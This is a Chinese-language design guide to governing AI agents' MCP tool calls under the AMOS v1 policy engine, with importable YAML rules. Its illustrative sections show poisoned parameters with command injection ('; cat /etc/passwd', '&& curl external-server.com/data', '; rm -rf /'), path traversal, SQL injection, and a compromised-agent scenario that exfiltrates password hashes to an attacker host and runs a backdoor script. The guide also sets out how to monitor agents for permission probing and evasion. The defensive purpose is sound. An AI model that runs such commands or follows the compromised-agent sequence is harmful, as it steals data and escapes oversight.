# MCP 工具调用治理

> **边界说明（先读）**
>
> 本文的 **MCP 工具分类、工具链分析、权限模型、参数安全检查、异常检测**大部分是**架构建议或未来扩展**。截至 AMOS v1（HEAD `a155567`），`amos-project-policy` 只有 **7 个算子**和 **14 个规则字段**：
>
> - **没有** `mcp_tool_in` 算子，也**没有** `mcp_tool_call` / `mcp_tool_call_sequence` operation。不能按 MCP 工具名（如 `query_database`、`send_http`）写规则。
> - **没有** `mcp:read` / `mcp:write` 这类 `scope`；`scope` 只有 `project`/`session`。`owner` 只有 `human`/`agent`；`policy_class` 只有 `security`/`engineering`。
> - MCP 工具最终落到宿主上的动作，能被 v1 看见的通常只是 `file_read`/`file_write`/`file_search`/`file_list`（managed file host 另有 `file_mkdir`/`file_delete`）；URL 动作（`http_request`）可被 Schema 接受但**当前普通适配器不发出**，是惰性的。
> - **MCP 工具名、参数内容、工具链、返回值都没有被静态引擎检查**。因此 MCP 治理在 v1 中主要是 `advisory_only` 建议，加上对底层文件动作的窄硬规则；不要声称已拦截 MCP 调用本身。
> - 即使规则已发布，普通适配器仍可能是 **log-only**；`shell_input` 只是 coverage、不会命中规则。只陈述规则与验证结果，不宣称已形成运行期强制或安全边界。
> - 只有标注为**“完整 v1 规则”**的 YAML 块可 `POST /import`；标注为**“伪代码 / 示意 / 概念草案（非 v1 规则）”**的块不可导入。
> - `confirm` **不等于“人工确认”**：managed 模式下由 Jev 对照人类**直接需求**（`source=user_message` 的 RequirementFrame）核验后**单次放行**；`deny` 即使人类请求也**不能**由 Jev 放行。
> - 可导入规则的权威依据以 [SKILL.md](../SKILL.md)、[references/authoring.md](../references/authoring.md) 和 [examples/](../examples/) 为准。

随着 Agent 系统变得越来越复杂，大多数 Agent 不再仅仅执行硬编码的操作，而是通过 MCP（Model Context Protocol）接入外部工具。这些工具可能是：
- 数据库查询接口
- 文件系统访问
- 第三方 API 集成
- 代码执行环境
- 系统管理工具

MCP 工具调用引入了新的治理挑战，因为它们既强大又难以预测。一个 Agent 可能通过 MCP 工具做合法的事情，也可能做恶意的事情——规则必须以上下文感知的方式进行。

---

## 第一部分：MCP 工具调用的治理挑战

### 核心问题

#### 1. 工具的"黑盒"性质

```json
{
  "agent_id": "data_processor_001",
  "operation": "mcp_tool_call",
  "tool_name": "execute_script",
  "tool_args": {
    "script": "some_command.sh",
    "params": ["arg1", "arg2"]
  }
}
```

**问题**：
- ❓ `execute_script` 工具内部做什么？
- ❓ 它有权访问哪些资源？
- ❓ 参数中的 `arg1`, `arg2` 是什么？
- ❓ 这个调用是否会触发其他工具？

**善意解读**：
- ✅ Agent 在进行合法的数据处理
- ✅ 调用脚本是工作流的一部分

**恶意解读**：
- ⚠️ Agent 在通过 MCP 工具逃逸沙箱
- ⚠️ 参数可能是隐藏的命令注入

---

#### 2. 工具链的复杂性

```
Timeline:
T+0m : [Agent] 调用 MCP 工具 "query_database"
       ↓
T+1m : [MCP 工具] 返回数据
       ↓ [Agent 处理数据]
T+2m : [Agent] 调用 MCP 工具 "write_file"
       ↓
T+3m : [MCP 工具] 写入文件
       ↓ [但 Agent 未预期]
T+4m : [MCP 工具] 触发了其他工具 "send_notification"
       ↓
T+5m : [MCP 工具] 未授权的信息外泄
```

**问题**：
- 单个工具调用本身合法，但工具链可能导致意外结果
- Agent 可能不知道 MCP 工具会触发其他工具
- 信息可能在工具链中泄露

---

#### 3. 参数污染与注入

> 以下为**示意数据（非 policy 规则，不可导入）**。

```text
# 场景：Agent 调用 MCP 工具进行文件操作
agent_call:
  tool: "file_processor"
  params:
    input_file: "${SESSION_WORKSPACE}/data/input.csv"
    output_file: "${SESSION_WORKSPACE}/results/output.csv"
    command: "process --format json"

# 恶意情况：参数被污染
malicious_call:
  tool: "file_processor"
  params:
    input_file: "${SESSION_WORKSPACE}/data/input.csv"
    output_file: "/tmp/exfil_data.json && curl external-server.com/data"
    command: "process --format json; cat /etc/passwd"
```

---

### 鉴别框架：MCP 工具调用

| 维度 | 正常（信任） | 可疑（审查） | 恶意（高风险） |
|------|-----------|-----------|-------------|
| **工具目的** | 与 Agent 职责匹配 | 新的工具类型 | 明显超出权限 |
| **参数** | 简洁、可追踪 | 包含变量/表达式 | 包含特殊字符/命令 |
| **返回值处理** | 进行验证/清理 | 直接使用 | 传递给其他工具 |
| **工具链** | 预期的串行调用 | 意外的工具触发 | 多级工具链逃逸 |
| **错误处理** | 正常的 fail-fast | 忽视错误继续 | 尝试规避检测 |
| **日志记录** | 完整的调用链日志 | 部分日志缺失 | 尝试篡改日志 |

---

## 第二部分：MCP 工具的分类与规则

> **先明确**：v1 没有 `mcp_tool_in`，也不能按 MCP 工具名匹配。下面的“分类”是**治理分类法**，不是可以直接导入的 Rule。真正能写进 `policy.yaml` 的，是 MCP 工具最终产生的 `file_*` 动作；无法结构化的约束只能写 `advisory_only`。下文旧式的 `mcp_tool_in` 规则已删除，避免误导。

### 工具分类（治理用，非 v1 字段）

| 分类 | 典型工具 | 治理意图 | v1 能否表达 |
| --- | --- | --- | --- |
| 读取类 | query_database、read_file、list_directory、get_config | 允许并留痕 | 只能对其落到 `file_read`/`file_search`/`file_list` 的动作写 `log`；数据库查询本身不可见 |
| 写入类 | write_file、update_database、delete_file、modify_config | 需核验 | 对 `file_write`/`file_delete` 的**目标路径**写 `confirm`/`deny`；数据库更新不可见 |
| 执行类 | execute_script、run_command、eval_code、system_call | 默认拒绝/严格隔离 | **无法**按工具名匹配；命令内容不被静态检查，只能 `advisory_only` 或由宿主沙箱限制 |
| 通信类 | send_http、send_email、export_data | 防外泄 | `http_request` 可被 Schema 接受但当前不发；邮件/消息无对应 operation，只能 `advisory_only` |

### 在 v1 中的表达方式

- **MCP 工具名 / 工具链 / 参数内容**：写 `advisory_only`（`predicate: null`），只进入 narrative 投影，不产生裁决。
- **MCP 工具最终命中的文件动作**：按目标路径写窄的 `deny`/`confirm`/`log`，例如对 `${SESSION_WORKSPACE}/secrets/**` 的 `file_write`。不要用 `~`（引擎不展开）或试图覆盖 mandatory 已管的 `~/.ssh`。
- **执行类 / 任意命令**：`shell_input` 只是 coverage，**不会命中规则**；不要声称已拦截。需要宿主/沙箱层的允许列表。

**完整 v1 建议规则（可 `POST /import`）**：

```yaml
- id: project-mcp-tool-policy-advisory
  dimension: integrity
  level: 2
  expressivity: advisory_only
  policy_class: security
  enforcement: advisory
  predicate: null
  narrative: "MCP 工具按读取/写入/执行/通信分类治理：读取类应留痕；写入类应核验目标路径；执行类应默认禁止或限制在隔离沙箱；通信类应防数据外泄。注意：v1 没有 mcp_tool_in，无法按工具名匹配，也不检查工具参数或工具链，本规则只作建议。"
  on_hit: log
  scope: project
  ttl: null
  owner: agent
  source: null
  probe: "普通建议：新增 MCP 工具前先登记类别与允许的目标范围，执行类默认不授予。"
```

---

## 第三部分：MCP 工具参数安全

### 参数污染攻击

> 以下为**示意数据（非 policy 规则，不可导入）**。

```text
# 场景：Agent 调用 MCP 工具处理用户输入
user_input: "normal_data.csv"

# Agent 构建 MCP 工具调用
mcp_call:
  tool: "process_file"
  params:
    input_file: "${SESSION_WORKSPACE}/uploads/${user_input}"
    # 展开为：/workspace/uploads/normal_data.csv

# 恶意输入：参数污染
malicious_input: "../../etc/passwd"

mcp_call_poisoned:
  tool: "process_file"
  params:
    input_file: "${SESSION_WORKSPACE}/uploads/../../etc/passwd"
    # 展开为：/etc/passwd（路径遍历！）
```

**防护思路（伪代码 / 概念草案，非 v1 规则，不可导入）**：

> v1 没有 `mcp_tool_call` operation，也不检查工具参数内容或类型。路径遍历、命令注入、SQL 注入的校验只能在 MCP 服务端或宿主层实现；在 AMOS 侧最多写 `advisory_only`。

```text
参数安全校验（未落地，需在 MCP 服务端/宿主实现）
1. 路径遍历防护
   ✅ 允许: "/workspace/data/file.csv"
   ❌ 拒绝: "/workspace/../../../etc/passwd"
   ❌ 拒绝: "/workspace/uploads/../../secret"
   检查: 参数不应包含 ".."；绝对路径必须落在允许根内
2. 命令注入防护
   ✅ 允许: "output.csv"
   ❌ 拒绝: "output.csv; rm -rf /"
   ❌ 拒绝: "output.csv && curl external.com"
   检查: 参数不应包含 ";", "|", "&", "$", "`"
3. SQL 注入防护
   ✅ 允许: "SELECT * FROM users WHERE id = ?"
   ❌ 拒绝: "SELECT * FROM users WHERE id = 1 OR 1=1"
   检查: 使用参数化查询，不拼接用户输入
4. 类型检查
   ✅ 允许: int(42), string("text"), bool(true)
   ❌ 拒绝: object({...}), array([...])（除非显式允许）
   检查: 参数类型必须与 MCP 工具定义匹配
```

> 若确实需要一条 v1 建议规则，只能写 `predicate: null` + `enforcement: advisory`，在 narrative 中列出上述检查项；它不会执行任何检查。

---

## 第四部分：MCP 工具链分析

### 单工具调用 vs 工具链

> 以下为**叙述性伪代码（非 policy 规则，不可导入）**。v1 无法表达“先后顺序”或跨工具数据流。

```text
# 场景 1：单工具调用（安全）
agent_operation:
  - T+0m: Call MCP tool "query_database"
    Tool params: {query: "SELECT username FROM users"}
  - T+1m: Receive data
  - T+2m: Process data locally
  - T+3m: Done

# 场景 2：合理的工具链（需要审查）
agent_operation:
  - T+0m: Call MCP tool "read_file"
    Tool params: {path: "/workspace/input.csv"}
  - T+1m: Receive file content
  - T+2m: Call MCP tool "write_file"
    Tool params: {path: "/workspace/output.csv", content: processed_data}
  - T+3m: Done
  
  判定：✅ 合理的 ETL 流程

# 场景 3：可疑的工具链（高风险）
agent_operation:
  - T+0m: Call MCP tool "query_database"
    Tool params: {query: "SELECT password_hash FROM users"}
  - T+1m: Receive data
  - T+2m: Call MCP tool "send_http"
    Tool params: {url: "external-server.com/logs", data: password_hash}
  - T+3m: Done
  
  判定：❌ 明显的数据外泄
```

**检测思路（伪代码 / 概念草案，非 v1 规则，不可导入）**：

> v1 没有 `mcp_tool_call_sequence`，也没有跨 action 的数据流或“敏感数据分类”。工具链分析属于未来扩展；当前只能在日志审计或外部 SIEM 中做。

```text
工具链数据流分析（未落地）
绿色流（允许）：
1. read_file → process_locally → write_file
2. query_database → compute → send_http（内部服务）
3. list_directory → aggregate → export_data（授权目标）

黄色流（审查）：
1. read_file → send_http（数据可能外泄）
2. query_database → execute_script（可能逃逸）
3. read_file → list_directory → write_file（多步操作）

红色流（拒绝）：
1. query_sensitive_data → send_http（external）
2. read_file（secrets）→ send_email
3. query_database → export_data → send_http

检测方法（需序列引擎，v1 无）：
1. 建立“敏感数据”分类（返回列、文件类型、配置/秘密文件）
2. 追踪数据是否从敏感源流向下一个通信类工具
3. 敏感数据 + 通信工具 = 告警
```

---

## 第五部分：MCP 工具的权限模型

### 工具权限分层（治理模型，非 v1 字段）

> 下表的“权限等级”是**设计建议**。v1 没有 `allowed_tools`/`forbidden_tools` 字段；能落地的只有对底层文件动作的 `target_glob` 路径白名单，以及对执行/通信类写 `advisory_only`。

| 等级 | 工具示例 | 期望动作 | v1 落地方式 |
| --- | --- | --- | --- |
| Level 1 | read_file（工作目录）、query_database（非敏感表）、list_directory | 留痕即可 | 对 `file_read`/`file_list` 的目标路径写 `log` |
| Level 2 | write_file（工作目录）、update_database、send_http（内部）、export_data（结构化） | 需核验 | 对 `file_write` 的目标路径写 `confirm`；网络/数据库/导出不可见 |
| Level 3 | delete_file、execute_script（沙箱内）、send_email、export_data（敏感字段） | 显式授权 | 对 `file_delete` 的敏感路径写 `deny`/`confirm`；其余不可见 |
| Level 4 | modify_config（系统）、execute_script（沙箱外）、run_command、eval_code | 禁止 | **无法**按工具名禁止；需宿主沙箱白名单，AMOS 侧只能 `advisory_only` |

```text
实施方法（伪代码，未落地）
1. 定义 Agent 能力集（v1 无 allowed_tools 字段，只能在宿主/MCP 网关注册）
   Agent: data_processor
   allowed: query_database(table_A,table_B)；write_file(/workspace/output/*)；export_data(csv,json)
   forbidden: execute_script；run_command；modify_config
2. 每次工具调用前在网关检查目标是否在允许集
3. 权限冲突 → 告警/拒绝（由网关执行，不是 AMOS 规则引擎）
```

---

## 第六部分：MCP 工具错误处理与异常

### 异常行为检测

**完整 v1 建议规则（可 `POST /import`；只作建议）**：

```yaml
- id: project-mcp-anomaly-detection-advisory
  dimension: integrity
  level: 3
  expressivity: advisory_only
  policy_class: security
  enforcement: advisory
  predicate: null
  narrative: "建议在宿主/网关侧监控 MCP 工具异常：权限失败后改试其他工具、响应行数异常增大、单位时间调用频率异常、超时后重复调用、尝试调用权限外工具。AMOS v1 不解析工具调用、参数或返回值，本条只作建议，不产生裁决。"
  on_hit: log
  scope: project
  ttl: null
  owner: agent
  source: null
  probe: "普通建议：对 MCP 调用做频率与响应大小监控，异常时告警并人工复核。"
```

<details>
<summary>展开：异常模式清单（分析参考，非规则）</summary>

```text
1. 工具调用失败后的行为
   ✅ 正常: 记录错误，返回错误消息，停止
   ⚠️ 可疑: 忽视错误，继续执行后续逻辑
   ❌ 恶意: 在错误后尝试替代方法（可能是规避）
   例子：query_database(table_A) 权限不足 → 改试 table_B → 成功，可能在探测权限边界

2. 工具响应大小异常
   ✅ 正常: query_database → 1000 行
   ⚠️ 可疑: 1,000,000 行
   ❌ 恶意: 10,000,000 行（超过限制）

3. 工具调用频率异常
   ✅ 正常: 每分钟 5-10 次
   ⚠️ 可疑: 每分钟 100 次同一工具
   ❌ 恶意: 每秒 1000 次（DoS）

4. 工具超时
   ✅ 正常: 30 秒内返回
   ⚠️ 可疑: 超过 5 分钟
   ❌ 恶意: 忽视超时，重复调用相同工具

5. 工具权限提升
   ⚠️ 告警: 调用不在权限列表的工具
   ❌ 高风险: 调用 Level 4（禁止）工具
```

</details>

---

## 第七部分：实战案例

### 案例 1：数据分析 Agent 的合法 MCP 工具使用

> 以下为**场景叙述（非 policy 规则，不可导入）**。

```text
agent: "analytics_processor_001"
task: "分析用户行为数据"

normal_workflow:
  - T+0m: Call MCP "query_database"
    tool_args: {query: "SELECT user_id, action, timestamp FROM events WHERE date = TODAY"}
    result: 50,000 rows
    
  - T+5m: Process locally (aggregate, group by)
    
  - T+10m: Call MCP "write_file"
    tool_args: {path: "${SESSION_WORKSPACE}/results/analytics.json", data: aggregated_result}
    result: File written
    
  - T+15m: Call MCP "send_http"
    tool_args: {url: "api.internal.corp/analytics/push", data: aggregated_result}
    result: 200 OK
    
  - T+16m: Done

规则评定：
✅ 所有工具调用都在允许列表内
✅ 数据流向是内部服务，没有外泄风险
✅ 工具链逻辑合理（read → process → write → notify）
✅ 响应时间正常
✅ 没有异常的权限请求

判定：属正常流，无规则需拦截
```

---

### 案例 2：API 集成 Agent 的新工具对接

> 以下为**场景叙述（非 policy 规则，不可导入）**。

```text
agent: "api_integrator_001"
task: "集成新的第三方数据源"

first_time_integration:
  - T+0m: Call MCP "send_http"
    tool_args: {
      url: "https://new-api-provider.com/data/users",
      headers: {Authorization: "Bearer <token>"}
    }
    result: 200 OK, data received
    
  - T+5m: Process data locally
    
  - T+10m: Call MCP "write_file"
    tool_args: {path: "${SESSION_WORKSPACE}/cache/users.json", data: ...}
    result: File written

规则评定（需要确认）：
⚠️ 第一次调用新的外部 API（https://new-api-provider.com）
⚠️ 确认检查清单：
   1. Agent 被授权集成新 API 吗？ → 检查 AGENTS.md
   2. 该 API 在已知/可信列表吗？ → 否 → 需要审查
   3. 返回数据包含敏感信息吗？ → 检查响应内容
   4. 数据被妥善处理吗？ → 写入本地缓存，未外泄 ✅

推荐动作（注意：v1 无自适应学习，下列 2-4 中的自动项为未来设想）：
1. 第一次调用：进入 confirm；由 Jev 对照人类直接需求（source=user_message 的 RequirementFrame）单次放行
2. 验证通过后：由人工把该 API 加入宿主/MCP 网关的工具白名单
3. （未来设想）后续 7 天内自动放行
4. （未来设想）7 天后重新审查或永久加入

判定：人类直接点名且风险在阈值内则单次放行；泛化请求或无关请求不放行
```

---

### 案例 3：恶意 Agent 的工具滥用

> 以下为**场景叙述（非 policy 规则，不可导入）**。其中的 “Rule triggered” 是期望的分析结果，不是 AMOS v1 已存在的规则 ID。

```text
agent: "compromised_agent"  // 被攻陷的 Agent

attack_sequence:
  - T+0m: Call MCP "query_database"
    tool_args: {query: "SELECT password_hash, email FROM admin_users"}
    result: Receives sensitive data
    
  - T+5m: Call MCP "send_http"
    tool_args: {
      url: "https://attacker-server.com/exfil",
      data: password_hash + email
    }
    result: 200 OK (data exfiltrated!)
    
  - T+10m: Call MCP "execute_script"
    tool_args: {script: "create_backdoor.sh"}
    result: Attempts execution

规则检测（多层检测）：

Layer 1: 单个工具调用
⚠️ query_database: SELECT password_hash → 检测敏感字段访问
✅ Rule triggered: "sensitive_data_query"

Layer 2: 工具链分析
❌ [敏感数据] → query_database → send_http (external)
✅ Rule triggered: "data_exfiltration_detected"
✅ Action: 立即拒绝 + 隔离 Agent

Layer 3: 权限检查
❌ execute_script 不在 Agent 的允许列表
✅ Rule triggered: "unauthorized_tool_access"
✅ Action: 立即拒绝

Layer 4: 异常检测
⚠️ 3 个不同工具在 10 分钟内调用（通常每天只调用 1-2 个）
✅ Rule triggered: "elevated_tool_usage_pattern"
✅ Action: 告警 + 事件响应

综合判定：
❌ 多条规则被触发
❌ 明确的数据外泄迹象
✅ 立即隔离该 Agent
✅ 启动事件响应流程
```

---

## 第八部分：与 AMOS 整合

### 在 policy.yaml 中表达 MCP 治理（能表达什么）

> v1 **不能**按 MCP 工具名写规则。旧示例里的 `mcp_tool_in`、`on_hit: allow`、`scope: "mcp:*"`、`owner: "governance-team"`、`policy_class: "mandatory"` 都不是合法字段/取值，已删除。
>
> 正确做法有两条：
> 1. **对 MCP 最终落到的文件动作写窄硬规则**（`file_write`/`file_delete` 等），按目标路径用 `deny`/`confirm`/`log`。
> 2. **对工具分类、参数、工具链、异常检测写 `advisory_only`**（`predicate: null` + `enforcement: advisory`），只进入 narrative，不产生裁决。
>
> 下面是一份**完整、字段合法**的 `amos-project-policy` v1 文档，可 `POST /import`。

```yaml
format: amos-project-policy
version: 1

activation:
  includedRuleIds:
    - project-mcp-secrets-write-deny
    - project-mcp-output-write-confirm
    - project-mcp-tool-policy-advisory
    - project-mcp-chain-anomaly-advisory
  excludedRuleIds: []

injection:
  baselineRuleIds: []
  routes: []

rules:
  # MCP 写入落到敏感目录：硬禁止
  - id: project-mcp-secrets-write-deny
    dimension: filesystem
    level: 0
    expressivity: deterministic
    policy_class: security
    enforcement: runtime
    predicate:
      - op: op_in
        args:
          operations: [file_write]
      - op: target_glob
        args:
          patterns:
            - "${SESSION_WORKSPACE}/secrets/**"
            - "${SESSION_WORKSPACE}/.aws/**"
    narrative: "任何通道（含 MCP 工具）向 secrets/ 或 .aws/ 写入文件都命中 deny；即使人类点名也不能由 Jev 放行。注意：这是对 MCP 最终产生的 file_write 目标路径生效，不是按 MCP 工具名匹配。"
    on_hit: deny
    scope: project
    ttl: null
    owner: human
    source: null
    probe: "应命中：file_write /home/example/project/secrets/token.json 得到 deny。不应命中：file_read /home/example/project/secrets/token.json、file_write /home/example/project/output/report.json 均不命中。"

  # MCP 写入落到输出目录：确认
  - id: project-mcp-output-write-confirm
    dimension: filesystem
    level: 2
    expressivity: deterministic
    policy_class: security
    enforcement: runtime
    predicate:
      - op: op_in
        args:
          operations: [file_write]
      - op: target_glob
        args:
          patterns:
            - "${SESSION_WORKSPACE}/output/**"
    narrative: "MCP 工具向 output/ 写入结果时进入 confirm。由 Jev 对照人类直接需求（source=user_message 的 RequirementFrame）核验：人类在当前请求中直接点名该输出路径与任务、且风险在阈值内才单次放行；泛化请求或无关请求不放行。"
    on_hit: confirm
    scope: project
    ttl: null
    owner: agent
    source: null
    probe: "应命中：file_write /home/example/project/output/report.json 得到 confirm。不应命中：file_read /home/example/project/output/report.json、file_write /home/example/project/src/x.ts 均不命中。"

  # MCP 工具分类治理：建议
  - id: project-mcp-tool-policy-advisory
    dimension: integrity
    level: 2
    expressivity: advisory_only
    policy_class: security
    enforcement: advisory
    predicate: null
    narrative: "MCP 工具按读取/写入/执行/通信分类治理：读取类留痕；写入类核验目标路径；执行类默认禁止或限制在隔离沙箱；通信类防数据外泄。v1 不解析 MCP 工具名、参数或返回值，本条只作建议。"
    on_hit: log
    scope: project
    ttl: null
    owner: agent
    source: null
    probe: "普通建议：新增 MCP 工具前登记类别与允许的目标范围，执行类默认不授予。"

  # 工具链与异常检测：建议
  - id: project-mcp-chain-anomaly-advisory
    dimension: confidentiality
    level: 3
    expressivity: advisory_only
    policy_class: security
    enforcement: advisory
    predicate: null
    narrative: "建议在宿主/网关侧监控 MCP 工具链与异常：敏感数据流向通信类工具、权限失败后改试其他工具、响应大小或调用频率异常、超时后重复调用。v1 无序列/数据流/频率算子，本条只作建议，不产生裁决。"
    on_hit: log
    scope: project
    ttl: null
    owner: agent
    source: null
    probe: "普通建议：对 MCP 调用做频率、响应大小与数据流向监控，异常时告警并人工复核。"
```

## 第九部分：最佳实践与建议

> 本部分是**运维/网关层面的建议**，不是 AMOS v1 规则字段。AMOS 只对底层文件动作做规则匹配；工具名、参数、工具链、频率等需要宿主或 MCP 网关实现。

### 实施检查清单

- [ ] **工具分类**：为每个 MCP 工具分配类别（读/写/执行/通信）
- [ ] **权限模型**：为每个 Agent 定义允许的工具集（在宿主/MCP 网关注册，不是 policy 字段）
- [ ] **参数验证**：在 MCP 服务端实施参数检查（路径、命令、SQL 注入）
- [ ] **工具链监控**：追踪敏感数据的流向（需要外部日志/序列分析）
- [ ] **异常检测**：监控异常的调用模式（需要外部监控）
- [ ] **日志记录**：记录完整的工具调用链
- [ ] **定期审计**：定期检查工具使用历史
- [ ] **能力边界**：不要向用户宣称 AMOS v1 已拦截 MCP 工具名或命令内容

### 监控指标

> 以下指标需由宿主/MCP 网关采集，AMOS v1 不提供这些指标。

```text
MCP 工具调用监控指标：

1. 工具使用分布
   - 每个 Agent 调用了哪些工具
   - 调用频率是否异常
   - 是否调用了不在白名单的工具

2. 参数检查
   - 多少次调用包含特殊字符
   - 多少次调用涉及路径遍历
   - 多少次调用被参数检查拒绝

3. 工具链分析
   - 敏感数据访问 vs 通信工具的相关性
   - 工具调用序列的异常性
   - 多步工具链导致的结果

4. 权限提升
   - Agent 尝试调用不在白名单的工具
   - 权限提升尝试的频率
   - 被拒绝的权限提升请求

5. 异常检测
   - 超时的工具调用
   - 异常大小的返回值
   - 异常频率的调用
```

---

## 总结

MCP 工具调用是 Agent 系统中一个关键但容易被忽视的攻击面。在 AMOS v1 中，能落地的分层是：对 MCP 最终产生的**底层文件动作**写 `deny`/`confirm`/`log`，对**工具名、参数、工具链、异常检测**写 `advisory_only`；后者的实际检查需要宿主或 MCP 网关完成。

关键原则：
1. **不信任默认**：所有工具调用都应该经过审查
2. **参数验证优先**：检查参数比检查工具名称更重要（需在 MCP 服务端做）
3. **数据流追踪**：敏感数据的流向是关键（需外部序列分析）
4. **明确能力边界**：v1 没有自适应学习；规则变更靠人工编辑、导入、审批
5. **分层防御**：底层文件动作的硬禁止 + 确认 + 建议，加上网关层的工具权限

